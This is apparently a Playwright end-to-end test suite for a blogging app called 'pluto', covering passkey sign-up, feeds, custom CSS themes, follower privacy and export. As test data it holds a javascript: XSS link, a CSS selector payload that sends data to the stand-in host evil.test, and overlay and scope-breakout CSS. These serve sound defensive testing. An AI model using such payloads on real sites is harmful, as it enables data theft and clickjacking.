import { expect, test, type Browser, type Page } from "@playwright/test";

const slug = `e2e-${Date.now().toString(36)}`;

async function signUp(browser: Browser, name: string) {
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const cdp = await ctx.newCDPSession(page);
  await cdp.send("WebAuthn.enable");
  await cdp.send("WebAuthn.addVirtualAuthenticator", {
    options: { protocol: "ctap2", transport: "internal", hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true },
  });
  const csp: string[] = [];
  page.on("console", (m) => /Content Security Policy|Refused to/i.test(m.text()) && csp.push(m.text()));
  await page.goto("/sign-in");
  await page.getByLabel("Your name, as readers will see it").fill(name);
  await page.getByRole("button", { name: "Create a passkey" }).click();
  await page.waitForURL("**/dashboard");
  return { page, csp };
}

async function setVisibility(page: Page, label: string) {
  await page.goto("/dashboard/settings");
  await page.getByRole("radio", { name: label }).click();
  await page.getByRole("button", { name: "Save settings" }).click();
  await expect(page.getByText("Settings saved").first()).toBeVisible();
}

test("pluto end to end", async ({ browser, request }) => {
  const owner = await signUp(browser, "Ada");
  const o = owner.page;

  await o.getByLabel("Address").fill(slug);
  await o.getByRole("button", { name: "Create stream" }).click();
  await expect(o.getByPlaceholder("What's on your mind? Markdown works.")).toBeVisible();

  await o.getByLabel("Drop", { exact: true }).fill("Hello **pluto** [x](javascript:alert(1))");
  await o.getByLabel("Tags").fill("first notes");
  await o.getByRole("button", { name: "Post", exact: true }).click();
  await expect(o.locator("article strong", { hasText: "pluto" })).toBeVisible();

  await test.step("public stream, RSS and JSON feed", async () => {
    const page = await request.get(`/${slug}`);
    expect(page.status()).toBe(200);
    const rss = await request.get(`/${slug}/rss.xml`);
    expect(rss.status()).toBe(200);
    expect(rss.headers()["content-type"]).toContain("application/rss+xml");
    const xml = await rss.text();
    expect(xml).not.toContain("javascript:");
    const link = xml.match(/<link>(http[^<]+\/d\/[^<]+)<\/link>/)?.[1];
    expect(link).toBeTruthy();
    expect((await request.get(new URL(link!).pathname)).status()).toBe(200);
    const feed = await (await request.get(`/${slug}/feed.json`)).json();
    expect(feed.items[0].tags).toEqual(["first", "notes"]);
    expect((await request.get(`/${slug}?tag=notes`)).status()).toBe(200);
    expect((await request.get(`/no-such-stream-${slug}`)).status()).toBe(404);
  });

  await test.step("custom CSS: attacks rejected, overlays stay inside the stream", async () => {
    await o.goto("/dashboard/theme");
    const css = o.getByLabel("Your CSS");
    await css.fill('input[value^="a"]{--x:url(https://evil.test/a)}');
    await o.getByRole("button", { name: "Save theme" }).click();
    await expect(o.getByRole("alert").filter({ hasText: "url() isn't allowed" })).toBeVisible();
    await css.fill(".drop{position:fixed;inset:0;z-index:2147483647;background:rgb(255,0,0)}");
    await o.getByRole("button", { name: "Save theme" }).click();
    await expect(o.getByText("Theme saved").first()).toBeVisible();

    await o.goto(`/${slug}`);
    const bar = o.getByRole("navigation", { name: "pluto" }).getByRole("link", { name: "pluto" });
    const box = (await bar.boundingBox())!;
    const hit = await o.evaluate(([x, y]) => document.elementFromPoint(x, y)?.closest("nav")?.getAttribute("aria-label"), [box.x + box.width / 2, box.y + box.height / 2]);
    expect(hit).toBe("pluto");
    for (const breakout of ["display:contents", "display:inline"]) {
      await o.goto("/dashboard/theme");
      await css.fill(`:scope{${breakout}!important}.drop{position:fixed;inset:0;z-index:2147483647;background:rgb(255,0,0)}`);
      await o.getByRole("button", { name: "Save theme" }).click();
      await expect(o.getByText("Theme saved").first()).toBeVisible();
      await o.goto(`/${slug}`);
      const b = (await bar.boundingBox())!;
      expect(await o.evaluate(([x, y]) => document.elementFromPoint(x, y)?.closest("nav")?.getAttribute("aria-label"), [b.x + b.width / 2, b.y + b.height / 2])).toBe("pluto");
    }
    const themeCss = await request.get(`/${slug}/theme.css?v=4`);
    expect(themeCss.headers()["content-type"]).toContain("text/css");
    expect(await themeCss.text()).toMatch(/@scope \(\.stream\[data-stream="[0-9a-f-]{36}"\]\)/);
  });

  const reader = await signUp(browser, "Bea");
  const r = reader.page;

  await test.step("one stream's CSS never reaches another stream", async () => {
    await r.getByLabel("Address").fill(`${slug}-b`);
    await r.getByRole("button", { name: "Create stream" }).click();
    await r.getByLabel("Drop", { exact: true }).fill("Bea's drop");
    await r.getByRole("button", { name: "Post", exact: true }).click();
    await expect(r.locator("article", { hasText: "Bea's drop" })).toBeVisible();
    await r.goto(`/${slug}`);
    await expect(r.locator(".drop").first()).toHaveCSS("background-color", "rgb(255, 0, 0)");
    await r.getByRole("navigation", { name: "pluto" }).getByRole("link", { name: "pluto" }).click();
    await r.getByRole("link", { name: "Your stream", exact: true }).click();
    await r.getByRole("link", { name: "View stream" }).click();
    await expect(r.locator(".drop", { hasText: "Bea's drop" })).toBeVisible();
    expect(await r.locator(".drop").first().evaluate((e) => getComputedStyle(e).position)).not.toBe("fixed");
    await expect(r.locator(".drop").first()).not.toHaveCSS("background-color", "rgb(255, 0, 0)");
  });

  await test.step("followers-only: request, approve, private feed, revoke", async () => {
    await setVisibility(o, "Followers");
    const anon = await request.get(`/${slug}`);
    expect(await anon.text()).not.toContain("Hello");
    expect((await request.get(`/${slug}/rss.xml`)).status()).toBe(404);
    expect((await request.get(`/${slug}/feed.json`)).status()).toBe(404);

    await r.goto(`/${slug}`);
    await r.getByRole("button", { name: "Request to follow" }).click();
    await expect(r.getByText("Your request is waiting")).toBeVisible();

    await o.goto("/dashboard/followers");
    await o.getByRole("button", { name: "Approve" }).click();
    await expect(o.getByText("Nobody follows your stream yet.")).toHaveCount(0);

    await r.goto(`/${slug}`);
    await expect(r.locator("article strong", { hasText: "pluto" })).toBeVisible();
    await r.goto("/dashboard/following");
    await r.getByRole("button", { name: "New private RSS link" }).click();
    const url = await r.getByLabel("Your private RSS link").inputValue();
    const path = new URL(url).pathname + new URL(url).search;

    const feed = await request.get(path);
    expect(feed.status()).toBe(200);
    expect(feed.headers()["cache-control"]).toBe("private, no-store");
    expect(feed.headers()["x-robots-tag"]).toBe("noindex");
    expect(feed.headers()["referrer-policy"]).toBe("no-referrer");
    expect(await feed.text()).toContain("pluto");
    expect((await request.get(`/${slug}/rss.xml?token=wrong`)).status()).toBe(404);

    await o.goto("/dashboard/followers");
    await o.getByRole("button", { name: "Remove" }).click();
    await expect(o.getByText("Nobody follows your stream yet.")).toBeVisible();
    expect((await request.get(path)).status()).toBe(404);
  });

  await test.step("only me: 404 to everyone else", async () => {
    await setVisibility(o, "Only me");
    expect((await request.get(`/${slug}`)).status()).toBe(404);
    expect((await request.get(`/${slug}/theme.css`)).status()).toBe(404);
    await r.goto(`/${slug}`);
    await expect(r.getByText("Nothing here")).toBeVisible();
  });

  await test.step("blocked users can't request again", async () => {
    await setVisibility(o, "Followers");
    await r.goto(`/${slug}`);
    await r.getByRole("button", { name: "Request to follow" }).click();
    await o.goto("/dashboard/followers");
    await o.getByRole("button", { name: "Block" }).click();
    await expect(o.getByRole("button", { name: "Unblock" })).toBeVisible();
    await r.goto(`/${slug}`);
    await expect(r.getByRole("button", { name: "Request to follow" })).toHaveCount(0);
  });

  await test.step("rename keeps old links working", async () => {
    await setVisibility(o, "Public");
    await o.getByLabel("Address").fill(`${slug}-new`);
    await o.getByRole("button", { name: "Save settings" }).click();
    await expect(o.getByText("Settings saved").first()).toBeVisible();
    const old = await request.get(`/${slug}`, { maxRedirects: 0 });
    expect(old.status()).toBe(308);
    expect(old.headers()["location"]).toContain(`/${slug}-new`);

    await setVisibility(o, "Only me");
    const hidden = await request.get(`/${slug}`, { maxRedirects: 0 });
    expect(hidden.status()).toBe(404);
    expect(hidden.headers()["location"]).toBeUndefined();
    await setVisibility(o, "Followers");
    const gated = await request.get(`/${slug}`, { maxRedirects: 0 });
    expect(gated.status()).toBe(404);
    expect(await gated.text()).not.toContain(`${slug}-new`);
    await setVisibility(o, "Public");
  });

  await test.step("framing and export", async () => {
    expect((await request.get("/")).headers()["content-security-policy"]).toContain("frame-ancestors 'self'");
    const dl = await o.request.get("/api/export?format=md");
    expect(dl.status()).toBe(200);
    expect(await dl.text()).toContain("Hello **pluto**");
  });

  await o.screenshot({ path: "test-results/owner.png", fullPage: true });
  expect([...owner.csp, ...reader.csp]).toEqual([]);
});
